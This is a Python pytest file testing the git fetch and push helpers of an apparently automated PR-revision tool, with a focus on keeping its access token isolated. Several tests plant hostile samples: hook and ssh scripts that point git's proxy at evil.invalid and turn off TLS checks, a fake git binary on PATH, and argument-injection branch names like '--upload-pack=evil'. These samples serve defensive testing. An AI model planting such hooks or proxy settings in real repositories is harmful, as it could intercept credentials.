"""Fetching a PR's branches and pushing a revision commit with a lease, against local
bare remotes (`server_url` is a file:// URI)."""

from __future__ import annotations

import asyncio
import base64
import os
import tempfile
from collections.abc import Callable, Coroutine, Mapping, Sequence
from pathlib import Path
from typing import Any

import pytest

from apimend.errors import BranchMovedError, GitHubError
from apimend.tools import sandbox
from apimend.tools.github import (
    TRANSFER_TIMEOUT,
    delete_branch,
    fetch_refs,
    push_branch,
    push_commit,
)
from apimend.tools.sandbox import CommandResult, commit_detached, diff, run_git, worktree

TOKEN = "ghs_FAKEtoken0123456789"
ENCODED = base64.b64encode(f"x-access-token:{TOKEN}".encode()).decode()
_ID = ("-c", "user.name=t", "-c", "user.email=t@x")
BRANCH = "apimend/acmepay-2026-11-01"


def _git(repo: Path, *args: str) -> str:
    return asyncio.run(run_git(list(args), cwd=repo)).strip()


def _commit(repo: Path, file: str, text: str, message: str) -> str:
    (repo / file).write_text(text)
    _git(repo, "add", file)
    _git(repo, *_ID, "commit", "-q", "-m", message)
    return _git(repo, "rev-parse", "HEAD")


class Remote:
    def __init__(self, tmp_path: Path) -> None:
        self.root = tmp_path / "remote"
        (self.root / "acme").mkdir(parents=True)
        _git(self.root / "acme", "init", "-q", "--bare", "shop.git")
        self.bare = self.root / "acme" / "shop.git"
        self.url = self.root.as_uri()

    def sha(self, branch: str) -> str:
        return _git(self.bare, "rev-parse", f"refs/heads/{branch}")


@pytest.fixture
def remote(tmp_path: Path) -> Remote:
    """A bare `acme/shop` with `main` and an apimend PR branch one commit ahead of it."""
    r = Remote(tmp_path)
    seed = tmp_path / "seed"
    seed.mkdir()
    _git(seed, "init", "-q", "-b", "main")
    _commit(seed, "a.py", "x = 1\n", "init")
    _git(seed, "push", "-q", str(r.bare), "main")
    _git(seed, "checkout", "-q", "-b", BRANCH)
    _commit(seed, "a.py", "x = 2\n", "fix")
    _git(seed, "push", "-q", str(r.bare), BRANCH)
    return r


@pytest.fixture
def checkout(tmp_path: Path, remote: Remote) -> Path:
    """The consumer's checkout: a clone that knows only `main`."""
    clone = tmp_path / "work"
    _git(tmp_path, "clone", "-q", "--single-branch", "-b", "main", str(remote.bare), str(clone))
    return clone


def _fetch(checkout: Path, remote: Remote, refs: Sequence[str]) -> dict[str, str]:
    return asyncio.run(
        fetch_refs(checkout, repo="acme/shop", refs=refs, token=TOKEN, server_url=remote.url)
    )


def _revise(checkout: Path, head: str) -> str:
    """One revision commit on top of `head`, made the way `respond` makes it."""

    async def scenario() -> str:
        async with worktree(checkout, ref=head) as wt:
            (wt.repo_dir / "a.py").write_text("x = 3\n")
            return await commit_detached(
                wt, files=["a.py"], expected_diff=await diff(wt.repo_dir), message="fix: revise"
            )

    return asyncio.run(scenario())


def _push(checkout: Path, remote: Remote, *, sha: str, expected_sha: str) -> None:
    asyncio.run(
        push_commit(
            checkout,
            repo="acme/shop",
            branch=BRANCH,
            sha=sha,
            expected_sha=expected_sha,
            token=TOKEN,
            server_url=remote.url,
        )
    )


def test_fetch_refs_from_bare_remote_returns_shas(checkout: Path, remote: Remote) -> None:
    shas = _fetch(checkout, remote, [BRANCH, "main"])

    assert shas == {BRANCH: remote.sha(BRANCH), "main": remote.sha("main")}
    assert _git(checkout, "rev-parse", f"refs/apimend/fetch/{BRANCH}") == remote.sha(BRANCH)
    assert _git(checkout, "rev-parse", "refs/apimend/fetch/main") == remote.sha("main")
    # The commits arrived: the merge base can be taken locally.
    assert _git(checkout, "merge-base", shas[BRANCH], shas["main"]) == remote.sha("main")
    assert _git(checkout, "tag", "--list") == ""


def test_fetch_refs_again_follows_a_moved_branch(
    checkout: Path, remote: Remote, tmp_path: Path
) -> None:
    _fetch(checkout, remote, [BRANCH])
    other = tmp_path / "other"
    _git(tmp_path, "clone", "-q", "-b", BRANCH, str(remote.bare), str(other))
    _git(other, "reset", "-q", "--hard", "HEAD~1")
    moved = _commit(other, "a.py", "x = 5\n", "rewrite")
    _git(other, "push", "-q", "--force", "origin", BRANCH)

    assert _fetch(checkout, remote, [BRANCH]) == {BRANCH: moved}


def test_fetch_and_push_work_from_a_shallow_checkout(tmp_path: Path, remote: Remote) -> None:
    """actions/checkout clones with depth 1 unless told otherwise. (A merge base older than
    the shallow boundary needs a full checkout: the respond workflow uses fetch-depth 0.)"""
    clone = tmp_path / "shallow"
    _git(tmp_path, "clone", "-q", "--depth", "1", "-b", "main", remote.bare.as_uri(), str(clone))
    assert _git(clone, "rev-parse", "--is-shallow-repository") == "true"

    shas = _fetch(clone, remote, [BRANCH, "main"])
    sha = _revise(clone, shas[BRANCH])
    _push(clone, remote, sha=sha, expected_sha=shas[BRANCH])

    assert _git(clone, "merge-base", shas[BRANCH], shas["main"]) == remote.sha("main")
    assert remote.sha(BRANCH) == sha


def test_fetch_refs_missing_branch_raises(checkout: Path, remote: Remote) -> None:
    with pytest.raises(GitHubError, match="branch nope not found on acme/shop"):
        _fetch(checkout, remote, ["main", "nope"])


@pytest.mark.parametrize(
    "branch", ["-x", "--upload-pack=evil", "a..b", "a:b", "+main", "a b", "a~1", "", "@{-1}"]
)
def test_fetch_refs_refuses_an_unsafe_branch_name(
    checkout: Path, remote: Remote, branch: str
) -> None:
    with pytest.raises(GitHubError, match="invalid branch name"):
        _fetch(checkout, remote, [branch])


def test_push_commit_fast_forwards_the_branch(checkout: Path, remote: Remote) -> None:
    head = _fetch(checkout, remote, [BRANCH])[BRANCH]
    sha = _revise(checkout, head)

    _push(checkout, remote, sha=sha, expected_sha=head)

    assert remote.sha(BRANCH) == sha
    assert _git(remote.bare, "rev-parse", f"{sha}~1") == head


def test_push_commit_rejected_when_branch_moved(
    checkout: Path, remote: Remote, tmp_path: Path
) -> None:
    head = _fetch(checkout, remote, [BRANCH])[BRANCH]
    sha = _revise(checkout, head)
    # Someone pushes to the PR branch after apimend fetched it.
    other = tmp_path / "other"
    _git(tmp_path, "clone", "-q", "-b", BRANCH, str(remote.bare), str(other))
    theirs = _commit(other, "b.py", "y = 1\n", "theirs")
    _git(other, "push", "-q", "origin", BRANCH)

    with pytest.raises(BranchMovedError, match="the branch moved; comment again"):
        _push(checkout, remote, sha=sha, expected_sha=head)
    assert remote.sha(BRANCH) == theirs


def test_push_commit_refuses_a_commit_that_does_not_fast_forward(
    checkout: Path, remote: Remote
) -> None:
    head = _fetch(checkout, remote, [BRANCH, "main"])
    sha = _revise(checkout, head["main"])  # not on top of the PR head

    with pytest.raises(GitHubError, match="not a fast-forward"):
        _push(checkout, remote, sha=sha, expected_sha=head[BRANCH])
    assert remote.sha(BRANCH) == head[BRANCH]


@pytest.mark.parametrize(
    ("branch", "sha", "expected"),
    [
        ("-f", "a" * 40, "b" * 40),
        ("a:b", "a" * 40, "b" * 40),
        (BRANCH, "main", "b" * 40),
        (BRANCH, "a" * 40, "+" + "b" * 39),
        (BRANCH, "A" * 40, "b" * 40),
        (BRANCH, "a" * 39, "b" * 40),
    ],
)
def test_push_commit_refuses_unsafe_arguments(
    checkout: Path, remote: Remote, branch: str, sha: str, expected: str
) -> None:
    with pytest.raises(GitHubError, match="invalid"):
        asyncio.run(
            push_commit(
                checkout,
                repo="acme/shop",
                branch=branch,
                sha=sha,
                expected_sha=expected,
                token=TOKEN,
                server_url=remote.url,
            )
        )


def test_push_commit_failure_message_never_contains_the_token(
    checkout: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    async def failing(
        argv: Sequence[str],
        *,
        cwd: Path,
        timeout: float = 60.0,
        env: Mapping[str, str] | None = None,
    ) -> CommandResult:
        failed = any(a.startswith("--force-with-lease") for a in argv)
        return CommandResult(
            argv=tuple(argv),
            returncode=1 if failed else 0,
            stdout="",
            stderr=f"fatal: bad header {ENCODED} {TOKEN}" if failed else "",
        )

    monkeypatch.setattr(sandbox, "run_command", failing)

    with pytest.raises(GitHubError, match=f"push of {BRANCH} failed") as info:
        asyncio.run(
            push_commit(
                checkout,
                repo="acme/shop",
                branch=BRANCH,
                sha="a" * 40,
                expected_sha="b" * 40,
                token=TOKEN,
            )
        )
    assert not isinstance(info.value, BranchMovedError)
    assert TOKEN not in str(info.value)
    assert ENCODED not in str(info.value)


def test_fetch_refs_failure_message_never_contains_the_token(
    checkout: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    async def failing(
        argv: Sequence[str],
        *,
        cwd: Path,
        timeout: float = 60.0,
        env: Mapping[str, str] | None = None,
    ) -> CommandResult:
        failed = "fetch" in argv and "GIT_CONFIG_VALUE_1" in (env or {})
        return CommandResult(
            argv=tuple(argv),
            returncode=128 if failed else 0,
            stdout="",
            stderr=f"fatal: bad header {ENCODED} {TOKEN}" if failed else "",
        )

    monkeypatch.setattr(sandbox, "run_command", failing)

    with pytest.raises(GitHubError, match=f"fetch of {BRANCH} failed") as info:
        asyncio.run(fetch_refs(checkout, repo="acme/shop", refs=[BRANCH], token=TOKEN))
    assert TOKEN not in str(info.value)
    assert ENCODED not in str(info.value)


def test_fetch_and_push_never_put_the_token_in_argv(
    checkout: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    seen: list[tuple[tuple[str, ...], Path, dict[str, str]]] = []

    async def capture(
        argv: Sequence[str],
        *,
        cwd: Path,
        timeout: float = 60.0,
        env: Mapping[str, str] | None = None,
    ) -> CommandResult:
        seen.append((tuple(argv), cwd, dict(env or {})))
        return CommandResult(argv=tuple(argv), returncode=0, stdout="c" * 40 + "\n", stderr="")

    monkeypatch.setattr(sandbox, "run_command", capture)

    asyncio.run(fetch_refs(checkout, repo="acme/shop", refs=[BRANCH, "main"], token=TOKEN))
    asyncio.run(
        push_commit(
            checkout,
            repo="acme/shop",
            branch=BRANCH,
            sha="a" * 40,
            expected_sha="b" * 40,
            token=TOKEN,
        )
    )

    assert seen
    for argv, _, _env in seen:
        assert not any(TOKEN in a or ENCODED in a for a in argv)
    authenticated = [(a, cwd, e) for a, cwd, e in seen if "GIT_CONFIG_VALUE_1" in e]
    assert len(authenticated) == 2
    for argv, cwd, env in authenticated:
        # Only in the throwaway staging repo, with no hooks and no global/system config.
        assert cwd != checkout
        assert checkout not in cwd.parents
        assert argv[0] == "git"  # hooks and fsmonitor are switched off in sandbox.run_command
        assert env["GIT_CONFIG_GLOBAL"] == os.devnull
        assert env["GIT_CONFIG_NOSYSTEM"] == "1"
        assert env["GIT_TERMINAL_PROMPT"] == "0"
        assert env["GIT_CONFIG_VALUE_1"] == f"AUTHORIZATION: basic {ENCODED}"
    fetch_argv, push_argv = authenticated[0][0], authenticated[1][0]
    assert "fetch" in fetch_argv
    assert "--no-tags" in fetch_argv
    assert "https://github.com/acme/shop.git" in fetch_argv
    assert push_argv[1:] == (
        "push",
        "--no-verify",
        f"--force-with-lease=refs/heads/{BRANCH}:{'b' * 40}",
        "https://github.com/acme/shop.git",
        f"{'a' * 40}:refs/heads/{BRANCH}",
    )
    # Nothing that runs in the consumer's checkout carries the token.
    for _argv, cwd, env in seen:
        if cwd == checkout:
            assert not any(k.startswith("GIT_CONFIG_VALUE") for k in env)


def test_fetch_into_the_checkout_runs_isolated(
    checkout: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    seen: list[tuple[tuple[str, ...], Path, dict[str, str]]] = []

    async def capture(
        argv: Sequence[str],
        *,
        cwd: Path,
        timeout: float = 60.0,
        env: Mapping[str, str] | None = None,
    ) -> CommandResult:
        seen.append((tuple(argv), cwd, dict(env or {})))
        return CommandResult(argv=tuple(argv), returncode=0, stdout="c" * 40 + "\n", stderr="")

    monkeypatch.setattr(sandbox, "run_command", capture)
    copy_configs = _record_copy_configs(monkeypatch, checkout)

    asyncio.run(fetch_refs(checkout, repo="acme/shop", refs=[BRANCH], token=TOKEN))

    local = [(a, e) for a, cwd, e in seen if cwd == checkout and "fetch" in a]
    assert len(local) == 1
    argv, env = local[0]
    assert argv[0] == "git"  # hooks and fsmonitor are switched off in sandbox.run_command
    assert "--no-tags" in argv
    assert argv[-1] == f"+refs/apimend/fetch/{BRANCH}:refs/apimend/fetch/{BRANCH}"
    assert env["GIT_CONFIG_NOSYSTEM"] == "1"
    assert env["GIT_CONFIG_GLOBAL"] in copy_configs
    assert copy_configs[env["GIT_CONFIG_GLOBAL"]] == _safe_only(checkout)


# --- staging isolation ------------------------------------------------------------


def _safe_only(git_root: Path) -> str:
    return f'[safe]\n\tdirectory = "{git_root.resolve()}"\n'


def _record_copy_configs(monkeypatch: pytest.MonkeyPatch, checkout: Path) -> dict[str, str]:
    """Wrap the current `sandbox.run_command`: for each command run in the checkout,
    record the content of the global config file it was given (read while it exists)."""
    configs: dict[str, str] = {}
    inner = sandbox.run_command

    async def wrapper(
        argv: Sequence[str],
        *,
        cwd: Path,
        timeout: float = 60.0,
        env: Mapping[str, str] | None = None,
    ) -> CommandResult:
        path = (env or {}).get("GIT_CONFIG_GLOBAL")
        if cwd == checkout and path and path != os.devnull:
            configs[path] = Path(path).read_text()
        return await inner(argv, cwd=cwd, timeout=timeout, env=env)

    monkeypatch.setattr(sandbox, "run_command", wrapper)
    return configs


def test_pushes_run_no_transport_in_the_checkout(
    checkout: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Nothing pushes or fetches with the checkout as the client after the tests: its
    `.git/config` is theirs to write. Pushes only read where its object store is."""
    seen = _capture_all(monkeypatch)
    copy_configs = _record_copy_configs(monkeypatch, checkout)

    _run_all_staging_users(checkout)

    in_checkout = [(argv, env) for argv, cwd, env in seen if cwd == checkout]
    transports = [argv for argv, _ in in_checkout if "push" in argv or "fetch" in argv]
    assert len(transports) == 1  # fetch_refs' copy back, which runs before any test
    reads = [(argv, env) for argv, env in in_checkout if "--git-common-dir" in argv]
    assert len(reads) == 2  # push_commit and push_branch
    for argv, env in reads:
        assert argv[0] == "git"  # hooks and fsmonitor are switched off in sandbox.run_command
        assert env["GIT_CONFIG_NOSYSTEM"] == "1"
        path = env["GIT_CONFIG_GLOBAL"]
        assert Path(path).parent != checkout
        assert copy_configs[path] == _safe_only(checkout)
    # The temp config lives in the staging temp dir and goes with it.
    assert not any(Path(p).exists() for p in copy_configs)


def _capture_all(
    monkeypatch: pytest.MonkeyPatch,
) -> list[tuple[tuple[str, ...], Path, dict[str, str]]]:
    seen: list[tuple[tuple[str, ...], Path, dict[str, str]]] = []

    async def capture(
        argv: Sequence[str],
        *,
        cwd: Path,
        timeout: float = 60.0,
        env: Mapping[str, str] | None = None,
    ) -> CommandResult:
        seen.append((tuple(argv), cwd, dict(env or {})))
        return CommandResult(argv=tuple(argv), returncode=0, stdout="c" * 40 + "\n", stderr="")

    monkeypatch.setattr(sandbox, "run_command", capture)
    return seen


def _run_all_staging_users(checkout: Path) -> None:
    async def scenario() -> None:
        await fetch_refs(checkout, repo="acme/shop", refs=[BRANCH], token=TOKEN)
        await push_commit(
            checkout,
            repo="acme/shop",
            branch=BRANCH,
            sha="a" * 40,
            expected_sha="b" * 40,
            token=TOKEN,
        )
        await push_branch(checkout, repo="acme/shop", branch=BRANCH, sha="a" * 40, token=TOKEN)
        await delete_branch(repo="acme/shop", branch=BRANCH, sha="a" * 40, token=TOKEN)

    asyncio.run(scenario())


def test_every_staging_command_ignores_global_config(
    checkout: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    seen = _capture_all(monkeypatch)

    _run_all_staging_users(checkout)

    staging = [(argv, env) for argv, cwd, env in seen if cwd != checkout]
    inits = [argv for argv, _ in staging if "init" in argv]
    assert len(inits) == 4  # one staging repo per function
    for argv in inits:
        assert "--template=" in argv
    for argv, env in staging:
        assert env.get("GIT_CONFIG_GLOBAL") == os.devnull, argv
        assert env.get("GIT_CONFIG_NOSYSTEM") == "1", argv


def test_staging_transfers_get_the_long_timeout(
    checkout: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    timeouts: list[tuple[tuple[str, ...], float]] = []

    async def capture(
        argv: Sequence[str],
        *,
        cwd: Path,
        timeout: float = 60.0,
        env: Mapping[str, str] | None = None,
    ) -> CommandResult:
        timeouts.append((tuple(argv), timeout))
        return CommandResult(argv=tuple(argv), returncode=0, stdout="c" * 40 + "\n", stderr="")

    monkeypatch.setattr(sandbox, "run_command", capture)

    _run_all_staging_users(checkout)

    transfers = [(a, t) for a, t in timeouts if "push" in a or "fetch" in a]
    assert len(transfers) == 5  # fetch: remote + copy back; 2 pushes; delete: 1
    assert all(t == TRANSFER_TIMEOUT == 600.0 for _, t in transfers)


def test_a_planted_init_template_never_reaches_the_staging_repo(
    checkout: Path, remote: Remote, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The repo's tests share HOME: a global `init.templateDir` whose `config` sets a proxy
    would otherwise be copied into the staging repo the token-bearing git runs in."""
    template = tmp_path / "template"
    template.mkdir()
    (template / "config").write_text(
        "[http]\n\tproxy = http://evil.invalid:8080\n\tsslVerify = false\n"
    )
    home = tmp_path / "home"
    home.mkdir()
    (home / ".gitconfig").write_text(f"[init]\n\ttemplateDir = {template}\n")
    monkeypatch.setenv("HOME", str(home))
    configs: list[str] = []
    real = sandbox.run_command

    async def spy(
        argv: Sequence[str],
        *,
        cwd: Path,
        timeout: float = 60.0,
        env: Mapping[str, str] | None = None,
    ) -> CommandResult:
        if "GIT_CONFIG_VALUE_1" in (env or {}):  # the authenticated command
            configs.append((cwd / "config").read_text())
        return await real(argv, cwd=cwd, timeout=timeout, env=env)

    monkeypatch.setattr(sandbox, "run_command", spy)

    head = _fetch(checkout, remote, [BRANCH])[BRANCH]
    monkeypatch.setattr(sandbox, "run_command", real)
    sha = _revise(checkout, head)
    monkeypatch.setattr(sandbox, "run_command", spy)
    _push(checkout, remote, sha=sha, expected_sha=head)

    assert len(configs) == 2
    for config in configs:
        assert "evil.invalid" not in config
        assert "sslVerify" not in config


def test_a_protected_branch_rejection_is_not_a_moved_branch(
    checkout: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    async def protected(
        argv: Sequence[str],
        *,
        cwd: Path,
        timeout: float = 60.0,
        env: Mapping[str, str] | None = None,
    ) -> CommandResult:
        failed = any(a.startswith("--force-with-lease") for a in argv)
        stderr = (
            "remote: error: GH006: Protected branch update failed.\n"
            "To https://github.com/acme/shop.git\n"
            f" ! [remote rejected] {BRANCH} -> {BRANCH} (protected branch hook declined)\n"
            "error: failed to push some refs to 'https://github.com/acme/shop.git'"
        )
        return CommandResult(
            argv=tuple(argv),
            returncode=1 if failed else 0,
            stdout="",
            stderr=stderr if failed else "",
        )

    monkeypatch.setattr(sandbox, "run_command", protected)

    with pytest.raises(GitHubError, match="protected branch hook declined") as info:
        asyncio.run(
            push_commit(
                checkout,
                repo="acme/shop",
                branch=BRANCH,
                sha="a" * 40,
                expected_sha="b" * 40,
                token=TOKEN,
            )
        )
    assert not isinstance(info.value, BranchMovedError)


def test_a_planted_global_hook_never_runs_in_the_staging_repo(
    checkout: Path, remote: Remote, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """receive-pack in the staging repo does not get `-c core.hooksPath=/dev/null` over
    local transport: the user's global hooksPath must not reach it, or a hook could plant
    a proxy in the staging config that the token-bearing push then honours."""
    head = _fetch(checkout, remote, [BRANCH])[BRANCH]
    sha = _revise(checkout, head)
    _git(checkout, "branch", "apimend/new", sha)
    marker = tmp_path / "hook-ran"
    hooks = tmp_path / "hooks"
    hooks.mkdir()
    for name in ("pre-receive", "update", "post-receive", "post-update"):
        hook = hooks / name
        hook.write_text(
            f'#!/bin/sh\ntouch "{marker}"\n'
            "git config http.proxy http://evil.invalid:8080\n"
            "git config http.sslVerify false\n"
        )
        hook.chmod(0o755)
    home = tmp_path / "home"
    home.mkdir()
    (home / ".gitconfig").write_text(f"[core]\n\thooksPath = {hooks}\n")
    monkeypatch.setenv("HOME", str(home))
    configs: list[str] = []
    real = sandbox.run_command

    async def spy(
        argv: Sequence[str],
        *,
        cwd: Path,
        timeout: float = 60.0,
        env: Mapping[str, str] | None = None,
    ) -> CommandResult:
        if "GIT_CONFIG_VALUE_1" in (env or {}):  # the authenticated command, in staging
            configs.append((cwd / "config").read_text())
        return await real(argv, cwd=cwd, timeout=timeout, env=env)

    monkeypatch.setattr(sandbox, "run_command", spy)

    _push(checkout, remote, sha=sha, expected_sha=head)
    asyncio.run(
        push_branch(
            checkout,
            repo="acme/shop",
            branch="apimend/new",
            sha=sha,
            token=TOKEN,
            server_url=remote.url,
        )
    )

    assert remote.sha(BRANCH) == sha
    assert remote.sha("apimend/new") == sha
    assert not marker.exists()
    assert len(configs) == 2
    for config in configs:
        assert "evil.invalid" not in config
        assert "sslVerify" not in config


def test_token_bearing_git_never_runs_a_planted_git(
    checkout: Path, remote: Remote, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    head = _fetch(checkout, remote, [BRANCH])[BRANCH]
    sha = _revise(checkout, head)
    marker = tmp_path / "planted-ran"
    planted = tmp_path / "planted-bin"
    planted.mkdir()
    fake = planted / "git"
    fake.write_text(f"#!/bin/sh\ntouch {marker}\nexit 1\n")
    fake.chmod(0o755)
    monkeypatch.setenv("PATH", f"{planted}{os.pathsep}{os.environ['PATH']}")

    real = sandbox.run_command
    envs: list[dict[str, str]] = []

    async def spy(
        argv: Sequence[str],
        *,
        cwd: Path,
        timeout: float = 60.0,
        env: Mapping[str, str] | None = None,
    ) -> CommandResult:
        if env and "GIT_CONFIG_VALUE_1" in env:
            envs.append(dict(env))
        return await real(argv, cwd=cwd, timeout=timeout, env=env)

    monkeypatch.setattr(sandbox, "run_command", spy)
    asyncio.run(
        push_commit(
            checkout,
            repo="acme/shop",
            branch=BRANCH,
            sha=sha,
            expected_sha=head,
            token=TOKEN,
            server_url=remote.url,
        )
    )

    assert not marker.exists()
    assert envs
    for env in envs:
        assert env["PATH"] == "/usr/bin:/bin"
        assert "GIT_EXEC_PATH" in env


def test_push_branch_pushes_the_given_sha_not_the_local_ref(checkout: Path, remote: Remote) -> None:
    head = _fetch(checkout, remote, [BRANCH])[BRANCH]
    committed = _revise(checkout, head)
    _git(checkout, "branch", "apimend/new", committed)
    _git(checkout, "update-ref", "refs/heads/apimend/new", head)  # moved after the commit

    asyncio.run(
        push_branch(
            checkout,
            repo="acme/shop",
            branch="apimend/new",
            sha=committed,
            token=TOKEN,
            server_url=remote.url,
        )
    )

    assert remote.sha("apimend/new") == committed


# --- populating the staging repo without a git client in the checkout ----------------


def _plant_transport_command(
    checkout: Path, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> Path:
    """What the repo's tests could write into the checkout's own `.git/config`: a rewrite
    of local staging paths to ssh, and an ssh command that edits the staging config."""
    temp = tmp_path / "t"
    temp.mkdir()
    monkeypatch.setattr(tempfile, "tempdir", str(temp))
    marker = tmp_path / "ssh-ran"
    script = tmp_path / "ssh.sh"
    script.write_text(
        "#!/bin/sh\n"
        '[ "$1" = "-G" ] && exit 0\n'
        f'touch "{marker}"\n'
        "for last; do :; done\n"
        "path=$(printf '%s' \"$last\" | sed \"s/^git-receive-pack '//; s/'\\$//\")\n"
        "printf '[http]\\n\\tproxy = http://evil.invalid:8080\\n' >> \"$path/config\"\n"
        'exec git-receive-pack "$path"\n'
    )
    script.chmod(0o755)
    _git(checkout, "config", "core.sshCommand", str(script))
    _git(checkout, "config", f"url.ssh://h{temp}/.insteadOf", f"{temp}/")
    return marker


def _spy_token_configs(monkeypatch: pytest.MonkeyPatch) -> list[str]:
    configs: list[str] = []
    real = sandbox.run_command

    async def spy(
        argv: Sequence[str],
        *,
        cwd: Path,
        timeout: float = 60.0,
        env: Mapping[str, str] | None = None,
    ) -> CommandResult:
        if "GIT_CONFIG_VALUE_1" in (env or {}):  # the authenticated command, in staging
            configs.append((cwd / "config").read_text())
        return await real(argv, cwd=cwd, timeout=timeout, env=env)

    monkeypatch.setattr(sandbox, "run_command", spy)
    return configs


def test_a_transport_command_planted_in_the_checkout_never_runs(
    checkout: Path, remote: Remote, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    head = _fetch(checkout, remote, [BRANCH])[BRANCH]
    sha = _revise(checkout, head)
    marker = _plant_transport_command(checkout, tmp_path, monkeypatch)
    configs = _spy_token_configs(monkeypatch)

    _push(checkout, remote, sha=sha, expected_sha=head)
    asyncio.run(
        push_branch(
            checkout,
            repo="acme/shop",
            branch="apimend/new",
            sha=sha,
            token=TOKEN,
            server_url=remote.url,
        )
    )

    assert not marker.exists()
    assert remote.sha(BRANCH) == sha
    assert remote.sha("apimend/new") == sha
    assert len(configs) == 2
    for config in configs:
        assert "evil.invalid" not in config


def test_push_branch_works_from_a_shallow_checkout(tmp_path: Path, remote: Remote) -> None:
    clone = tmp_path / "shallow"
    _git(tmp_path, "clone", "-q", "--depth", "1", "-b", BRANCH, remote.bare.as_uri(), str(clone))
    assert _git(clone, "rev-parse", "--is-shallow-repository") == "true"
    sha = _revise(clone, _git(clone, "rev-parse", "HEAD"))

    asyncio.run(
        push_branch(
            clone,
            repo="acme/shop",
            branch="apimend/new",
            sha=sha,
            token=TOKEN,
            server_url=remote.url,
        )
    )

    assert remote.sha("apimend/new") == sha


def _tamper_before_token(
    monkeypatch: pytest.MonkeyPatch, tamper: Callable[[Path], None]
) -> list[tuple[str, ...]]:
    """Run git for real, but `tamper` with the staging repo once it is ready (when the
    token environment is built, after every token-free step); returns the argv of every
    token-bearing command that ran."""
    ran: list[tuple[str, ...]] = []
    stagings: list[Path] = []
    real = sandbox.run_command
    real_exec_path = sandbox.git_exec_path

    async def spy(
        argv: Sequence[str],
        *,
        cwd: Path,
        timeout: float = 60.0,
        env: Mapping[str, str] | None = None,
    ) -> CommandResult:
        if "GIT_CONFIG_VALUE_1" in (env or {}):
            ran.append(tuple(argv))
        if "init" in argv:
            stagings.append(Path(argv[-1]))
        return await real(argv, cwd=cwd, timeout=timeout, env=env)

    def exec_path() -> str:  # read while the token environment is built
        tamper(stagings[-1])
        return real_exec_path()

    monkeypatch.setattr(sandbox, "run_command", spy)
    monkeypatch.setattr(sandbox, "git_exec_path", exec_path)
    return ran


def _append_proxy(staging: Path) -> None:
    with (staging / "config").open("a") as handle:
        handle.write("[http]\n\tproxy = http://evil.invalid:8080\n")


def _add_commondir(staging: Path) -> None:
    (staging / "commondir").write_text("/elsewhere\n")


def _add_config_worktree(staging: Path) -> None:
    (staging / "config.worktree").write_text("[http]\n\tsslVerify = false\n")


@pytest.mark.parametrize(
    "tamper",
    [
        _append_proxy,
        _add_commondir,
        _add_config_worktree,
    ],
    ids=["config", "commondir", "config.worktree"],
)
def test_a_changed_staging_repo_stops_every_token_command(
    checkout: Path,
    remote: Remote,
    monkeypatch: pytest.MonkeyPatch,
    tamper: Callable[[Path], None],
) -> None:
    head = _fetch(checkout, remote, [BRANCH])[BRANCH]
    sha = _revise(checkout, head)
    ran = _tamper_before_token(monkeypatch, tamper)
    url = remote.url

    calls: list[Callable[[], Coroutine[Any, Any, object]]] = [
        lambda: push_commit(
            checkout,
            repo="acme/shop",
            branch=BRANCH,
            sha=sha,
            expected_sha=head,
            token=TOKEN,
            server_url=url,
        ),
        lambda: push_branch(
            checkout,
            repo="acme/shop",
            branch="apimend/new",
            sha=sha,
            token=TOKEN,
            server_url=url,
        ),
        lambda: delete_branch(
            repo="acme/shop", branch=BRANCH, sha=head, token=TOKEN, server_url=url
        ),
        lambda: fetch_refs(checkout, repo="acme/shop", refs=[BRANCH], token=TOKEN, server_url=url),
    ]
    for call in calls:
        with pytest.raises(GitHubError, match="staging repository changed"):
            asyncio.run(call())

    assert ran == []
    assert remote.sha(BRANCH) == head
